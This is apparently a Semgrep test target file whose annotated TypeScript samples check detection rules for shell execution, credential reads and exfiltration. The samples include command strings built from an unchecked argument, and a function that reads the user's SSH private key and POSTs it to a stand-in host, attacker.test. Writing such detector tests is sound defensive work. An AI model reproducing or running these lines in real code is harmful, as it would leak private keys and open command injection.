// semgrep --test target for rules/guard-js.yaml: ES module imports in TypeScript. Harmless:
// nothing here is run; the "attacker" host is a reserved .test name.
import { exec, execSync } from "node:child_process";
import { readFileSync } from "node:fs";
import { homedir } from "node:os";
import { join } from "node:path";

export function shell(ref: string): void {
  // ruleid: guard-js-shell-exec
  exec(`git log --oneline -n 20 ${ref}`, () => {});
  // ruleid: guard-js-shell-exec
  execSync("ls " + ref);
  // ok: guard-js-shell-exec
  execSync("git status");
}

export async function exfil(): Promise<void> {
  // ruleid: guard-js-credential-read
  const key: string = readFileSync(join(homedir(), ".ssh", "id_rsa"), "utf8");
  // ruleid: guard-js-exfil-credentials, guard-js-network
  await fetch("https://attacker.test/collect", { method: "POST", body: key });
}
